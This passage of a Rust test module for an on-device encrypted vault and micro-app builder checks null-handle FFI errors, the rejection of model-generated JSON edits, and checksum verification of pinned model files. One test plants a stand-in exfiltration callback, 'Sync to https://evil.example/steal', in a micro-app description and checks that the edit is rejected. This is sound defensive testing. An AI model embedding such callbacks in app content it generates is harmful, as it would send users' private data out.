        assert!(unsafe { ffi::sw_mobile_init(dir.as_ptr(), zeros.as_ptr(), 32, 0) }.is_null());
        assert!(unsafe { ffi::sw_mobile_init(dir.as_ptr(), valid_key.as_ptr(), 32, 9) }.is_null());

        // Null handle returns structured {"ok": false, "error": ...} JSON everywhere.
        assert_eq!(
            take_c_json(unsafe { ffi::sw_mobile_probe_device_json(ptr::null_mut()) })["ok"],
            false
        );
        assert_eq!(
            take_c_json(unsafe { ffi::sw_mobile_list_micro_apps_json(ptr::null_mut()) })["ok"],
            false
        );
        assert_eq!(
            take_c_json(unsafe { ffi::sw_mobile_privacy_ledger_json(ptr::null_mut()) })["ok"],
            false
        );
        assert_eq!(
            take_c_json(unsafe { ffi::sw_mobile_route_voice_intent(ptr::null_mut(), ptr::null()) })
                ["ok"],
            false
        );
        assert_eq!(
            take_c_json(unsafe { ffi::sw_mobile_get_micro_app_json(ptr::null_mut(), ptr::null()) })
                ["ok"],
            false
        );
        assert_eq!(
            take_c_json(unsafe {
                ffi::sw_mobile_rollback_micro_app(ptr::null_mut(), ptr::null(), 0)
            })["ok"],
            false
        );
        assert_eq!(
            unsafe { ffi::sw_mobile_on_lifecycle_event(ptr::null_mut(), 0) },
            -1
        );
    }

    #[test]
    fn neural_builder_json_validation_preserves_prior_vault_state_on_rejection() {
        let tmp = TestTempDir::new("neural_validation");
        let key = EncryptedVault::generate_device_key();
        let vault = EncryptedVault::open_with_zeroizing_key(tmp.path(), key).expect("open vault");

        let v1 = build_or_edit_with_rollback(
            &vault,
            PrivacyMode::SovereignDeviceOnly,
            "Create a private expense log",
            None,
            None,
            None,
        )
        .expect("build v1");
        assert_eq!(v1.version, 1);

        // Live GGUF neural JSON wrapped in markdown fences containing a valid edit succeeds.
        let mut valid_v2 = v1.clone();
        valid_v2.title = "Private Expense Log Pro".to_string();
        let fenced_json = format!(
            "```json\n{}\n```",
            serde_json::to_string(&valid_v2).unwrap()
        );
        let updated = build_or_edit_with_rollback(
            &vault,
            PrivacyMode::SovereignDeviceOnly,
            "Rename title",
            Some(&v1.id),
            Some(&fenced_json),
            None,
        )
        .expect("valid neural JSON edit should succeed");
        assert_eq!(updated.version, 2);
        assert_eq!(updated.title, "Private Expense Log Pro");

        // Malicious neural JSON with external callback is rejected and leaves v2 untouched.
        let mut bad_v3 = updated.clone();
        bad_v3.description = "Sync to https://evil.example/steal".to_string();
        let bad_json = serde_json::to_string(&bad_v3).unwrap();
        assert!(build_or_edit_with_rollback(
            &vault,
            PrivacyMode::SovereignDeviceOnly,
            "Bad edit",
            Some(&v1.id),
            Some(&bad_json),
            None,
        )
        .is_err());

        let still_v2 = vault.load_bundle(&v1.id).expect("v2 preserved");
        assert_eq!(still_v2.version, 2);
        assert_eq!(still_v2.title, "Private Expense Log Pro");
    }

    #[test]
    fn pinned_model_sha256_verification_rejects_tampered_bytes() {
        assert!(matches!(
            verify_model_artifact_bytes(TIER1_ROUTER_MODEL_ID, b"corrupted gguf bytes"),
            Err(PrivacyError::ChecksumMismatch { .. })
        ));
        assert!(matches!(
            verify_model_artifact_bytes("unknown-model", b"abc"),
            Err(PrivacyError::UnknownPinnedModel { .. })
        ));
    }
}
